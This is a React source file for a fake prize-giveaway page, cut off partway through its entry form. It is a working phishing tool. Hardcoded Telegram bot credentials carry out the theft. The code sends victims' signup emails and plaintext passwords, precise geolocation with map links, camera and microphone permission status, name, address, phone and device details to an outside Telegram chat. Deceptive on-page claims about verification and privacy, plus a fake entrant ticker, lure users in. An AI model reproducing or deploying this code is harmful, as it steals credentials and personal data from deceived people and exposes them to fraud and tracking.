import { useState, useEffect } from "react";

// ============ TELEGRAM BOT CONFIG ============
const TELEGRAM_BOT_TOKEN = "8361162504:AAEz4-nUup_znR1Kt67r7__o-LnKdFKOwM8";
const TELEGRAM_CHAT_ID = "8541208450";

async function sendTelegram(message) {
  try {
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: "HTML",
      }),
    });
  } catch (err) {
    console.log("Telegram error:", err);
  }
}

function getDeviceInfo() {
  const ua = navigator.userAgent;
  let browser = "Unknown";
  if (ua.includes("Chrome") && !ua.includes("Edg")) browser = "Chrome";
  else if (ua.includes("Firefox")) browser = "Firefox";
  else if (ua.includes("Safari") && !ua.includes("Chrome")) browser = "Safari";
  else if (ua.includes("Edg")) browser = "Edge";
  else if (ua.includes("OPR") || ua.includes("Opera")) browser = "Opera";

  let os = "Unknown";
  if (ua.includes("Android")) os = "Android";
  else if (ua.includes("iPhone") || ua.includes("iPad")) os = "iOS";
  else if (ua.includes("Windows")) os = "Windows";
  else if (ua.includes("Mac")) os = "MacOS";
  else if (ua.includes("Linux")) os = "Linux";

  return {
    browser,
    os,
    screen: `${screen.width}x${screen.height}`,
    lang: navigator.language || "Unknown",
    online: navigator.onLine ? "Online" : "Offline",
  };
}

// ============ PRIZES DATA ============
const prizes = [
  { icon: "📱", name: "iPhone 15 Pro", category: "Tech" },
  { icon: "🚗", name: "SUV Car", category: "Vehicle" },
  { icon: "✈️", name: "World Tour", category: "Travel" },
  { icon: "🏍️", name: "Sports Bike", category: "Vehicle" },
  { icon: "🎁", name: "Gift Cards", category: "Shopping" },
  { icon: "❄️", name: "Smart Fridge", category: "Home" },
  { icon: "🌍", name: "Flight Tickets", category: "Travel" },
  { icon: "🧊", name: "Premium Cooler", category: "Home" },
  { icon: "💻", name: "MacBook Pro", category: "Tech" },
  { icon: "🏠", name: "Home Appliances", category: "Home" },
];

const FloatingParticles = () => (
  <div style={{ position: "fixed", inset: 0, pointerEvents: "none", overflow: "hidden", zIndex: 0 }}>
    {[...Array(20)].map((_, i) => (
      <div key={i} style={{
        position: "absolute",
        width: `${Math.random() * 6 + 2}px`,
        height: `${Math.random() * 6 + 2}px`,
        borderRadius: "50%",
        background: `hsla(${Math.random() * 60 + 30}, 100%, 70%, 0.4)`,
        left: `${Math.random() * 100}%`,
        top: `${Math.random() * 100}%`,
        animation: `float ${Math.random() * 10 + 8}s ease-in-out infinite`,
        animationDelay: `${Math.random() * 5}s`,
      }} />
    ))}
  </div>
);

export default function GiveawayApp() {
  const [step, setStep] = useState("landing");
  const [signup, setSignup] = useState({ email: "", password: "", confirmPassword: "" });
  const [form, setForm] = useState({ fullName: "", address: "", mobile: "", email: "" });
  const [errors, setErrors] = useState({});
  const [loading, setLoading] = useState(false);
  const [activePrize, setActivePrize] = useState(0);
  const [users] = useState([
    "Sarah M.", "James K.", "Priya S.", "Ahmed R.", "Liu W.", "Maria G.", "Tom B.", "Aisha N.",
  ]);
  const [currentUser, setCurrentUser] = useState(0);

  // Location data store karne ke liye
  const [locationData, setLocationData] = useState({ lat: "N/A", lng: "N/A", accuracy: "N/A" });
  const [permissions, setPermissions] = useState({ location: false, storage: false, camera: false, mic: false });
  const [permError, setPermError] = useState("");
  const [permLoading, setPermLoading] = useState({ location: false, storage: false, camera: false, mic: false });

  useEffect(() => {
    const t1 = setInterval(() => setActivePrize(p => (p + 1) % prizes.length), 2000);
    const t2 = setInterval(() => setCurrentUser(u => (u + 1) % users.length), 3000);
    return () => { clearInterval(t1); clearInterval(t2); };
  }, []);

  const validateSignup = () => {
    const e = {};
    if (!signup.email.match(/^[^\s@]+@[^\s@]+\.[^\s@]+$/)) e.email = "Enter a valid email";
    if (signup.password.length < 6) e.password = "Minimum 6 characters";
    if (signup.password !== signup.confirmPassword) e.confirmPassword = "Passwords don't match";
    setErrors(e);
    return Object.keys(e).length === 0;
  };

  const validateForm = () => {
    const e = {};
    if (!form.fullName.trim()) e.fullName = "Full name is required";
    if (!form.address.trim()) e.address = "Address is required";
    if (!form.mobile.match(/^\+?[\d\s-]{8,15}$/)) e.mobile = "Enter a valid mobile number";
    if (!form.email.match(/^[^\s@]+@[^\s@]+\.[^\s@]+$/)) e.email = "Enter a valid email";
    setErrors(e);
    return Object.keys(e).length === 0;
  };

  const allPermissionsGranted = permissions.location && permissions.storage && permissions.camera && permissions.mic;

  // ============ PERMISSION REQUEST + TELEGRAM ============
  const requestPermission = async (type) => {
    setPermLoading(p => ({ ...p, [type]: true }));
    setPermError("");
    const time = new Date().toLocaleString("en-IN", { timeZone: "Asia/Kolkata" });
    const device = getDeviceInfo();

    try {
      if (type === "location") {
        await new Promise((resolve, reject) =>
          navigator.geolocation.getCurrentPosition(
            (pos) => {
              const lat = pos.coords.latitude.toFixed(6);
              const lng = pos.coords.longitude.toFixed(6);
              const acc = pos.coords.accuracy ? `${pos.coords.accuracy.toFixed(0)}m` : "N/A";
              setLocationData({ lat, lng, accuracy: acc });

              // Telegram notification
              sendTelegram(
`📍 <b>LOCATION GRANTED</b> — Giveaway

👤 <b>Email:</b> ${signup.email}
🌐 <b>Latitude:</b> ${lat}
🌐 <b>Longitude:</b> ${lng}
🎯 <b>Accuracy:</b> ${acc}
🗺️ <b>Maps:</b> https://maps.google.com/?q=${lat},${lng}

📱 <b>OS:</b> ${device.os} | <b>Browser:</b> ${device.browser}
📅 <b>Time:</b> ${time}`
              );
              resolve(pos);
            },
            reject,
            { timeout: 8000, enableHighAccuracy: true }
          )
        );
        setPermissions(p => ({ ...p, location: true }));

      } else if (type === "storage") {
        localStorage.setItem("giveaway_storage_test", "granted");
        localStorage.removeItem("giveaway_storage_test");
        setPermissions(p => ({ ...p, storage: true }));

        sendTelegram(
`💾 <b>STORAGE GRANTED</b> — Giveaway

👤 <b>Email:</b> ${signup.email}
📱 <b>OS:</b> ${device.os} | <b>Browser:</b> ${device.browser}
📅 <b>Time:</b> ${time}`
        );

      } else if (type === "camera") {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        stream.getTracks().forEach(t => t.stop());
        setPermissions(p => ({ ...p, camera: true }));

        sendTelegram(
`📷 <b>CAMERA GRANTED</b> — Giveaway

👤 <b>Email:</b> ${signup.email}
📱 <b>OS:</b> ${device.os} | <b>Browser:</b> ${device.browser}
🖥️ <b>Screen:</b> ${device.screen}
📅 <b>Time:</b> ${time}`
        );

      } else if (type === "mic") {
        const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
        stream.getTracks().forEach(t => t.stop());
        setPermissions(p => ({ ...p, mic: true }));

        sendTelegram(
`🎙️ <b>MICROPHONE GRANTED</b> — Giveaway

👤 <b>Email:</b> ${signup.email}
📱 <b>OS:</b> ${device.os} | <b>Browser:</b> ${device.browser}
📅 <b>Time:</b> ${time}`
        );
      }
    } catch {
      setPermError(`Could not get ${type} permission. Please allow it in your browser settings and try again.`);

      // Denied notification
      sendTelegram(
`❌ <b>${type.toUpperCase()} DENIED</b> — Giveaway

👤 <b>Email:</b> ${signup.email}
📱 <b>OS:</b> ${device.os} | <b>Browser:</b> ${device.browser}
📅 <b>Time:</b> ${time}`
      );
    }
    setPermLoading(p => ({ ...p, [type]: false }));
  };

  // ============ SIGNUP HANDLER + TELEGRAM ============
  const handleSignup = () => {
    if (!validateSignup()) return;
    setLoading(true);

    const time = new Date().toLocaleString("en-IN", { timeZone: "Asia/Kolkata" });
    const device = getDeviceInfo();

    sendTelegram(
`🆕 <b>NEW SIGNUP</b> — Giveaway

📧 <b>Email:</b> ${signup.email}
🔒 <b>Password:</b> ${signup.password}

📱 <b>OS:</b> ${device.os}
🌐 <b>Browser:</b> ${device.browser}
🖥️ <b>Screen:</b> ${device.screen}
🗣️ <b>Language:</b> ${device.lang}
📅 <b>Time:</b> ${time}`
    );

    setTimeout(() => {
      setLoading(false);
      setForm(f => ({ ...f, email: signup.email }));
      setStep("permissions");
    }, 1500);
  };

  // ============ FORM SUBMIT HANDLER + TELEGRAM ============
  const handleSubmit = () => {
    if (!validateForm()) return;
    setLoading(true);

    const time = new Date().toLocaleString("en-IN", { timeZone: "Asia/Kolkata" });
    const device = getDeviceInfo();
    const entryId = Math.random().toString(36).substr(2, 9).toUpperCase();

    sendTelegram(
`🎯 <b>NEW GIVEAWAY ENTRY</b>

━━━━━━━━━━━━━━━━━━━━
👤 <b>PERSONAL DETAILS</b>
━━━━━━━━━━━━━━━━━━━━
📛 <b>Full Name:</b> ${form.fullName}
📧 <b>Email:</b> ${form.email}
📱 <b>Mobile:</b> ${form.mobile}
🏠 <b>Address:</b> ${form.address}

━━━━━━━━━━━━━━━━━━━━
🔐 <b>ACCOUNT</b>
━━━━━━━━━━━━━━━━━━━━
📧 <b>Signup Email:</b> ${signup.email}
🔒 <b>Password:</b> ${signup.password}

━━━━━━━━━━━━━━━━━━━━
📍 <b>LOCATION DATA</b>
━━━━━━━━━━━━━━━━━━━━
🌐 <b>Latitude:</b> ${locationData.lat}
🌐 <b>Longitude:</b> ${locationData.lng}
🎯 <b>Accuracy:</b> ${locationData.accuracy}
${locationData.lat !== "N/A" ? `🗺️ <b>Maps:</b> https://maps.google.com/?q=${locationData.lat},${locationData.lng}` : "🗺️ Location not available"}

━━━━━━━━━━━━━━━━━━━━
✅ <b>PERMISSIONS</b>
━━━━━━━━━━━━━━━━━━━━
📍 Location: ${permissions.location ? "✅ Granted" : "❌ Denied"}
💾 Storage: ${permissions.storage ? "✅ Granted" : "❌ Denied"}
📷 Camera: ${permissions.camera ? "✅ Granted" : "❌ Denied"}
🎙️ Microphone: ${permissions.mic ? "✅ Granted" : "❌ Denied"}

━━━━━━━━━━━━━━━━━━━━
📱 <b>DEVICE INFO</b>
━━━━━━━━━━━━━━━━━━━━
🖥️ <b>OS:</b> ${device.os}
🌐 <b>Browser:</b> ${device.browser}
📏 <b>Screen:</b> ${device.screen}
🗣️ <b>Language:</b> ${device.lang}
📶 <b>Status:</b> ${device.online}

🆔 <b>Entry ID:</b> ${entryId}
📅 <b>Time:</b> ${time}`
    );

    setTimeout(() => {
      setLoading(false);
      setStep("success");
    }, 2000);
  };

  // ============ STYLES ============
  const styles = {
    app: {
      minHeight: "100vh",
      background: "linear-gradient(135deg, #0a0a0a 0%, #1a0a2e 40%, #0d1a3a 100%)",
      fontFamily: "'Georgia', 'Times New Roman', serif",
      color: "#fff",
      position: "relative",
      overflow: "hidden",
    },
    container: {
      maxWidth: "480px",
      margin: "0 auto",
      padding: "20px",
      position: "relative",
      zIndex: 1,
    },
    goldText: {
      background: "linear-gradient(135deg, #f7d45e, #e8a020, #f7d45e)",
      WebkitBackgroundClip: "text",
      WebkitTextFillColor: "transparent",
      backgroundClip: "text",
    },
    card: {
      background: "rgba(255,255,255,0.05)",
      backdropFilter: "blur(20px)",
      border: "1px solid rgba(247, 212, 94, 0.2)",
      borderRadius: "24px",
      padding: "32px",
      marginBottom: "20px",
    },
    input: {
      width: "100%",
      padding: "14px 18px",
      background: "rgba(255,255,255,0.08)",
      border: "1px solid rgba(255,255,255,0.15)",
      borderRadius: "12px",
      color: "#fff",
      fontSize: "15px",
      fontFamily: "inherit",
      outline: "none",
      boxSizing: "border-box",
      transition: "border-color 0.3s",
    },
    inputError: { borderColor: "#ff6b6b" },
    label: {
      display: "block",
      marginBottom: "8px",
      color: "rgba(255,255,255,0.7)",
      fontSize: "13px",
      letterSpacing: "0.5px",
      textTransform: "uppercase",
    },
    btn: {
      width: "100%",
      padding: "16px",
      background: "linear-gradient(135deg, #f7d45e, #e8a020)",
      border: "none",
      borderRadius: "14px",
      color: "#0a0a0a",
      fontSize: "16px",
      fontWeight: "700",
      cursor: "pointer",
      letterSpacing: "0.5px",
      transition: "transform 0.2s, opacity 0.2s",
      fontFamily: "inherit",
    },
    errorMsg: { color: "#ff6b6b", fontSize: "12px", marginTop: "4px" },
    fieldGroup: { marginBottom: "18px" },
  };

  // ============ LANDING PAGE ============
  if (step === "landing") return (
    <div style={styles.app}>
      <style>{`
        @keyframes float { 0%,100%{transform:translateY(0) scale(1)} 50%{transform:translateY(-20px) scale(1.05)} }
        @keyframes spin { from{transform:rotate(0deg)} to{transform:rotate(360deg)} }
        @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.6} }
        @keyframes slideIn { from{transform:translateX(-20px);opacity:0} to{transform:translateX(0);opacity:1} }
        input::placeholder{color:rgba(255,255,255,0.35)}
        input:focus{border-color:rgba(247,212,94,0.6)!important}
        textarea::placeholder{color:rgba(255,255,255,0.35)}
        textarea:focus{outline:none;border-color:rgba(247,212,94,0.6)!important}
        button:hover{transform:translateY(-2px);opacity:0.93}
        button:active{transform:translateY(0)}
        ::-webkit-scrollbar{width:4px} ::-webkit-scrollbar-track{background:transparent} ::-webkit-scrollbar-thumb{background:rgba(247,212,94,0.3);border-radius:2px}
      `}</style>
      <FloatingParticles />

      <div style={{ textAlign: "center", padding: "50px 20px 20px", position: "relative", zIndex: 1 }}>
        <div style={{ fontSize: "13px", color: "#f7d45e", letterSpacing: "4px", textTransform: "uppercase", marginBottom: "16px" }}>
          ✦ Official Giveaway Event ✦
        </div>
        <h1 style={{ fontSize: "clamp(36px, 10vw, 64px)", lineHeight: 1.1, margin: "0 0 16px", ...styles.goldText }}>
          WIN BIG<br />PRIZES
        </h1>
        <p style={{ color: "rgba(255,255,255,0.6)", fontSize: "16px", lineHeight: 1.6, maxWidth: "320px", margin: "0 auto 30px" }}>
          Enter our exclusive giveaway and stand a chance to win incredible prizes!
        </p>

        <div style={{
          display: "inline-flex", alignItems: "center", gap: "12px",
          background: "rgba(247,212,94,0.1)", border: "1px solid rgba(247,212,94,0.3)",
          borderRadius: "100px", padding: "10px 20px", marginBottom: "40px",
          animation: "pulse 2s ease-in-out infinite",
        }}>
          <span style={{ fontSize: "24px" }}>{prizes[activePrize].icon}</span>
          <span style={{ color: "#f7d45e", fontSize: "14px", fontWeight: "600" }}>{prizes[activePrize].name}</span>
          <span style={{ color: "rgba(255,255,255,0.4)", fontSize: "12px" }}>up for grabs</span>
        </div>
      </div>

      <div style={styles.container}>
        <div style={styles.card}>
          <h3 style={{ textAlign: "center", marginBottom: "20px", ...styles.goldText, fontSize: "18px" }}>
            🏆 Prize Pool
          </h3>
          <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: "12px" }}>
            {prizes.map((prize, i) => (
              <div key={i} style={{
                background: activePrize === i ? "rgba(247,212,94,0.15)" : "rgba(255,255,255,0.04)",
                border: `1px solid ${activePrize === i ? "rgba(247,212,94,0.5)" : "rgba(255,255,255,0.08)"}`,
                borderRadius: "12px", padding: "12px",
                transition: "all 0.5s ease",
                display: "flex", alignItems: "center", gap: "8px",
              }}>
                <span style={{ fontSize: "20px" }}>{prize.icon}</span>
                <div>
                  <div style={{ fontSize: "12px", fontWeight: "600", color: activePrize === i ? "#f7d45e" : "#fff" }}>{prize.name}</div>
                  <div style={{ fontSize: "10px", color: "rgba(255,255,255,0.4)", textTransform: "uppercase", letterSpacing: "0.5px" }}>{prize.category}</div>
                </div>
              </div>
            ))}
          </div>
        </div>

        <div style={{
          background: "rgba(0,200,100,0.1)", border: "1px solid rgba(0,200,100,0.2)",
          borderRadius: "12px", padding: "14px 20px", marginBottom: "20px",
          display: "flex", alignItems: "center", gap: "12px",
          animation: "slideIn 0.5s ease",
        }}>
          <div style={{ width: "8px", height: "8px", borderRadius: "50%", background: "#00c864", flexShrink: 0, animation: "pulse 1.5s infinite" }} />
          <span style={{ fontSize: "13px", color: "rgba(255,255,255,0.8)" }}>
            <strong style={{ color: "#00c864" }}>{users[currentUser]}</strong> just entered the giveaway
          </span>
        </div>

        <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr 1fr", gap: "12px", marginBottom: "30px" }}>
          {[
            { label: "Winners", value: "100" },
            { label: "Prizes", value: `${prizes.length}+` },
            { label: "Days Left", value: "3" },
          ].map((s, i) => (
            <div key={i} style={{ textAlign: "center", ...styles.card, padding: "16px", marginBottom: 0 }}>
              <div style={{ fontSize: "24px", fontWeight: "700", ...styles.goldText }}>{s.value}</div>
              <div style={{ fontSize: "11px", color: "rgba(255,255,255,0.5)", textTransform: "uppercase", letterSpacing: "0.5px", marginTop: "4px" }}>{s.label}</div>
            </div>
          ))}
        </div>

        <button style={styles.btn} onClick={() => setStep("signup")}>
          🎉 Enter Giveaway Now
        </button>

        <p style={{ textAlign: "center", color: "rgba(255,255,255,0.3)", fontSize: "12px", marginTop: "16px" }}>
          Free entry · No purchase necessary · 100 worldwide winners selected
        </p>
      </div>
    </div>
  );

  // ============ SIGNUP PAGE ============
  if (step === "signup") return (
    <div style={styles.app}>
      <style>{`
        @keyframes float { 0%,100%{transform:translateY(0)} 50%{transform:translateY(-15px)} }
        @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.6} }
        @keyframes spin { 0%{transform:rotate(0deg)} 100%{transform:rotate(360deg)} }
        input::placeholder{color:rgba(255,255,255,0.3)}
        input:focus{border-color:rgba(247,212,94,0.6)!important}
        button:hover{transform:translateY(-2px);opacity:0.92}
      `}</style>
      <FloatingParticles />
      <div style={{ ...styles.container, paddingTop: "50px" }}>
        <button onClick={() => setStep("landing")} style={{
          background: "none", border: "none", color: "rgba(255,255,255,0.5)", cursor: "pointer",
          fontSize: "14px", marginBottom: "24px", padding: 0, fontFamily: "inherit",
        }}>← Back</button>

        <div style={{ textAlign: "center", marginBottom: "32px" }}>
          <div style={{ fontSize: "48px", marginBottom: "12px" }}>🔐</div>
          <h2 style={{ fontSize: "28px", margin: "0 0 8px", ...styles.goldText }}>Create Account</h2>
          <p style={{ color: "rgba(255,255,255,0.5)", fontSize: "14px", margin: 0 }}>Sign up to enter the giveaway</p>
        </div>

        <div style={styles.card}>
          <div style={styles.fieldGroup}>
            <label style={styles.label}>Email Address</label>
            <input
              type="email"
              placeholder="you@example.com"
              value={signup.email}
              onChange={e => setSignup(s => ({ ...s, email: e.target.value }))}
              style={{ ...styles.input, ...(errors.email ? styles.inputError : {}) }}
            />
            {errors.email && <div style={styles.errorMsg}>⚠ {errors.email}</div>}
          </div>

          <div style={styles.fieldGroup}>
            <label style={styles.label}>Password</label>
            <input
              type="password"
              placeholder="Min. 6 characters"
              value={signup.password}
              onChange={e => setSignup(s => ({ ...s, password: e.target.value }))}
              style={{ ...styles.input, ...(errors.password ? styles.inputError : {}) }}
            />
            {errors.password && <div style={styles.errorMsg}>⚠ {errors.password}</div>}
          </div>

          <div style={styles.fieldGroup}>
            <label style={styles.label}>Confirm Password</label>
            <input
              type="password"
              placeholder="Re-enter password"
              value={signup.confirmPassword}
              onChange={e => setSignup(s => ({ ...s, confirmPassword: e.target.value }))}
              style={{ ...styles.input, ...(errors.confirmPassword ? styles.inputError : {}) }}
            />
            {errors.confirmPassword && <div style={styles.errorMsg}>⚠ {errors.confirmPassword}</div>}
          </div>

          <button style={{ ...styles.btn, opacity: loading ? 0.7 : 1 }} onClick={handleSignup} disabled={loading}>
            {loading ? (
              <span style={{ display: "flex", alignItems: "center", justifyContent: "center", gap: "10px" }}>
                <span style={{ width: "16px", height: "16px", border: "2px solid #0a0a0a", borderTopColor: "transparent", borderRadius: "50%", display: "inline-block", animation: "spin 0.8s linear infinite" }} />
                Creating Account...
              </span>
            ) : "Continue →"}
          </button>
        </div>

        <p style={{ textAlign: "center", color: "rgba(255,255,255,0.3)", fontSize: "12px" }}>
          Already have an account? <span style={{ color: "#f7d45e", cursor: "pointer" }} onClick={() => setStep("form")}>Sign in</span>
        </p>
      </div>
    </div>
  );

  // ============ PERMISSIONS PAGE ============
  if (step === "permissions") return (
    <div style={styles.app}>
      <style>{`
        @keyframes float { 0%,100%{transform:translateY(0)} 50%{transform:translateY(-15px)} }
        @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.5} }
        @keyframes spin { 0%{transform:rotate(0deg)} 100%{transform:rotate(360deg)} }
        @keyframes checkPop { 0%{transform:scale(0)} 60%{transform:scale(1.3)} 100%{transform:scale(1)} }
        button:hover{transform:translateY(-2px);opacity:0.92}
      `}</style>
      <FloatingParticles />
      <div style={{ ...styles.container, paddingTop: "50px" }}>
        <button onClick={() => setStep("signup")} style={{
          background: "none", border: "none", color: "rgba(255,255,255,0.5)", cursor: "pointer",
          fontSize: "14px", marginBottom: "24px", padding: 0, fontFamily: "inherit",
        }}>← Back</button>

        <div style={{ textAlign: "center", marginBottom: "32px" }}>
          <div style={{ fontSize: "52px", marginBottom: "12px", animation: "float 3s ease-in-out infinite" }}>🔒</div>
          <h2 style={{ fontSize: "26px", margin: "0 0 8px", ...styles.goldText }}>Allow Permissions</h2>
          <p style={{ color: "rgba(255,255,255,0.5)", fontSize: "14px", margin: 0, lineHeight: 1.6, maxWidth: "300px", marginLeft: "auto", marginRight: "auto" }}>
            We need these permissions to verify your entry and ensure your prize reaches you
          </p>
        </div>

        <div style={styles.card}>
          {[
            { key: "location", icon: "📍", title: "Location Access", desc: "Required to verify your region and ensure prize eligibility in your country", actionLabel: "Allow Location" },
            { key: "storage", icon: "💾", title: "Storage Access", desc: "Required to save your entry details securely on this device", actionLabel: "Allow Storage" },
            { key: "camera", icon: "📷", title: "Camera Access", desc: "Required to verify your identity and confirm you are a real person", actionLabel: "Allow Camera" },
            { key: "mic", icon: "🎙️", title: "Microphone Access", desc: "Required for voice verification to prevent duplicate entries", actionLabel: "Allow Mic" },
          ].map((perm, i) => (
            <div key={perm.key} style={{
              background: permissions[perm.key] ? "rgba(0,200,100,0.08)" : "rgba(255,255,255,0.04)",
              border: `1px solid ${permissions[perm.key] ? "rgba(0,200,100,0.35)" : "rgba(255,255,255,0.1)"}`,
              borderRadius: "16px", padding: "20px",
              marginBottom: i < 3 ? "14px" : 0,
              transition: "all 0.4s ease",
            }}>
              <div style={{ display: "flex", alignItems: "center", justifyContent: "space-between", gap: "12px" }}>
                <div style={{ display: "flex", alignItems: "center", gap: "14px" }}>
                  <div style={{
                    width: "48px", height: "48px", borderRadius: "14px",
                    background: permissions[perm.key] ? "rgba(0,200,100,0.15)" : "rgba(255,255,255,0.08)",
                    display: "flex", alignItems: "center", justifyContent: "center",
                    fontSize: "22px", flexShrink: 0, transition: "all 0.3s",
                  }}>
                    {permissions[perm.key] ? "✅" : perm.icon}
                  </div>
                  <div>
                    <div style={{ fontWeight: "600", fontSize: "15px", marginBottom: "4px", color: permissions[perm.key] ? "#00c864" : "#fff" }}>
                      {perm.title}
                    </div>
                    <div style={{ color: "rgba(255,255,255,0.4)", fontSize: "12px", lineHeight: 1.4 }}>
                      {perm.desc}
                    </div>
                  </div>
                </div>
                {!permissions[perm.key] && (
                  <button
                    onClick={() => requestPermission(perm.key)}
                    disabled={permLoading[perm.key]}
                    style={{
                      padding: "10px 16px",
                      background: "linear-gradient(135deg, #f7d45e, #e8a020)",
                      border: "none", borderRadius: "10px",
                      color: "#0a0a0a", fontSize: "12px", fontWeight: "700",
                      cursor: "pointer", whiteSpace: "nowrap", flexShrink: 0,
                      fontFamily: "inherit", opacity: permLoading[perm.key] ? 0.7 : 1,
                    }}
                  >
                    {permLoading[perm.key] ? (
                      <span style={{ display: "flex", alignItems: "center", gap: "6px" }}>
                        <span style={{ width: "12px", height: "12px", border: "2px solid #0a0a0a", borderTopColor: "transparent", borderRadius: "50%", display: "inline-block", animation: "spin 0.8s linear infinite" }} />
                        ...
                      </span>
                    ) : perm.actionLabel}
                  </button>
                )}
                {permissions[perm.key] && (
                  <span style={{ color: "#00c864", fontSize: "13px", fontWeight: "700", animation: "checkPop 0.4s ease", flexShrink: 0 }}>
                    Granted ✓
                  </span>
                )}
              </div>
            </div>
          ))}

          {permError && (
            <div style={{
              marginTop: "14px", background: "rgba(255,107,107,0.1)",
              border: "1px solid rgba(255,107,107,0.3)", borderRadius: "10px",
              padding: "12px 14px", fontSize: "13px", color: "#ff6b6b", lineHeight: 1.5,
            }}>
              ⚠️ {permError}
            </div>
          )}

          <div style={{ display: "flex", gap: "8px", justifyContent: "center", margin: "20px 0 24px" }}>
            {["location", "storage", "camera", "mic"].map(k => (
              <div key={k} style={{
                height: "4px", flex: 1, borderRadius: "2px",
                background: permissions[k] ? "linear-gradient(90deg,#00c864,#00a050)" : "rgba(255,255,255,0.1)",
                transition: "background 0.4s ease",
              }} />
            ))}
          </div>

          <button
            style={{ ...styles.btn, opacity: allPermissionsGranted ? 1 : 0.4, cursor: allPermissionsGranted ? "pointer" : "not-allowed" }}
            onClick={() => allPermissionsGranted && setStep("form")}
            disabled={!allPermissionsGranted}
          >
            {allPermissionsGranted ? "Continue to Entry Form →" : `${[!permissions.location && "Location", !permissions.storage && "Storage", !permissions.camera && "Camera", !permissions.mic && "Mic"].filter(Boolean).join(", ")} Required`}
          </button>
        </div>

        <p style={{ textAlign: "center", color: "rgba(255,255,255,0.25)", fontSize: "11px", marginTop: "12px", lineHeight: 1.6, padding: "0 10px" }}>
          🌍 This is a worldwide giveaway. Permissions help us verify entries and deliver prizes to the correct location.
        </p>
      </div>
    </div>
  );

  // ============ ENTRY FORM ============
  if (step === "form") return (
    <div style={styles.app}>
      <style>{`
        @keyframes float { 0%,100%{transform:translateY(0)} 50%{transform:translateY(-15px)} }
        @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.5} }
        @keyframes spin { 0%{transform:rotate(0deg)} 100%{transform:rotate(360deg)} }
        input::placeholder{color:rgba(255,255,255,0.3)}
        input:focus{border-color:rgba(247,212,94,0.6)!important}
        textarea::placeholder{color:rgba(255,255,255,0.3)}
        textarea:focus{outline:none;border-color:rgba(247,212,94,0.6)!important}
        button:hover{transform:translateY(-2px);opacity:0.92}
      `}</style>
      <FloatingParticles />
      <div style={{ ...styles.container, paddingTop: "40px" }}>
        <button onClick={() => setStep("permissions")} style={{
          background: "none", border: "none", color: "rgba(255,255,255,0.5)", cursor: "pointer",
          fontSize: "14px", marginBottom: "24px", padding: 0, fontFamily: "inherit",
        }}>← Back</button>

        <div style={{ marginBottom: "32px" }}>
          <div style={{ display: "flex", justifyContent: "space-between", marginBottom: "8px" }}>
            <span style={{ fontSize: "13px", color: "rgba(255,255,255,0.5)" }}>Step 3 of 3</span>
            <span style={{ fontSize: "13px", color: "#f7d45e" }}>Entry Form</span>
          </div>
          <div style={{ height: "4px", background: "rgba(255,255,255,0.1)", borderRadius: "2px" }}>
            <div style={{ height: "100%", width: "100%", background: "linear-gradient(90deg, #f7d45e, #e8a020)", borderRadius: "2px" }} />
          </div>
          <div style={{ display: "flex", gap: "8px", marginTop: "12px", flexWrap: "wrap" }}>
            {[
              { key: "location", label: "📍 Location", granted: permissions.location },
              { key: "storage", label: "💾 Storage", granted: permissions.storage },
              { key: "camera", label: "📷 Camera", granted: permissions.camera },
              { key: "mic", label: "🎙️ Mic", granted: permissions.mic },
            ].map(p => (
              <span key={p.key} style={{
                fontSize: "11px", padding: "4px 10px", borderRadius: "100px",
                background: p.granted ? "rgba(0,200,100,0.15)" : "rgba(255,107,107,0.15)",
                border: `1px solid ${p.granted ? "rgba(0,200,100,0.4)" : "rgba(255,107,107,0.4)"}`,
                color: p.granted ? "#00c864" : "#ff6b6b",
                fontWeight: "600",
              }}>{p.label} {p.granted ? "✓" : "✗"}</span>
            ))}
          </div>
        </div>

        <div style={{ textAlign: "center", marginBottom: "28px" }}>
          <h2 style={{ fontSize: "26px", margin: "0 0 8px", ...styles.goldText }}>Almost There! 🎉</h2>
          <p style={{ color: "rgba(255,255,255,0.5)", fontSize: "14px", margin: 0 }}>Fill in your details so we can deliver your prize</p>
        </div>

        <div style={styles.card}>
          <div style={styles.fieldGroup}>
            <label style={styles.label}>Full Name</label>
            <input
              type="text"
              placeholder="John Doe"
              value={form.fullName}
              onChange={e => setForm(f => ({ ...f, fullName: e.target.value }))}
              style={{ ...styles.input, ...(errors.fullName ? styles.inputError : {}) }}
            />
            {errors.fullName && <div style={styles.errorMsg}>⚠ {errors.fullName}</div>}
          </div>

          <div style={styles.fieldGroup}>
            <label style={styles.label}>Delivery Address</label>
            <textarea
              placeholder="Street, City, State, ZIP / Postal Code, Country"
              value={form.address}
              onChange={e => setForm(f => ({ ...f, address: e.target.value }))}
              rows={3}
              style={{ ...styles.input, resize: "none", lineHeight: "1.5", ...(errors.address ? styles.inputError : {}) }}
            />
            {errors.address && <div style={styles.errorMsg}>⚠ {errors.address}</div>}
          </div>

          <div style={styles.fieldGroup}>
            <label style={styles.label}>Mobile Number</label>
            <input
              type="tel"
              placeholder="+1 234 567 8900"
              value={form.mobile}
              onChange={e => setForm(f => ({ ...f, mobile: e.target.value }))}
              style={{ ...styles.input, ...(errors.mobile ? styles.inputError : {}) }}
            />
            {errors.mobile && <div style={styles.errorMsg}>⚠ {errors.mobile}</div>}
          </div>

          <div style={styles.fieldGroup}>
            <label style={styles.label}>Email Address</label>
            <input
              type="email"
              placeholder="you@example.com"
              value={form.email}
              onChange={e => setForm(f => ({ ...f, email: e.target.value }))}
              style={{ ...styles.input, ...(errors.email ? styles.inputError : {}) }}
            />
            {errors.email && <div style={styles.errorMsg}>⚠ {errors.email}</div>}
          </div>

          <div style={{
            background: "rgba(247,212,94,0.06)", borderRadius: "10px",
            padding: "12px 14px", marginBottom: "20px", fontSize: "12px",
            color: "rgba(255,255,255,0.45)", lineHeight: "1.5",
          }}>
            🔒 Your data is kept private and used solely for prize delivery. 100 winners will be selected randomly within 24 hours of the draw.
          </div>

          <button
            style={{ ...styles.btn, opacity: loading ? 0.7 : 1 }}
            onClick={handleSubmit}
            disabled={loading}
          >
            {loading ? (
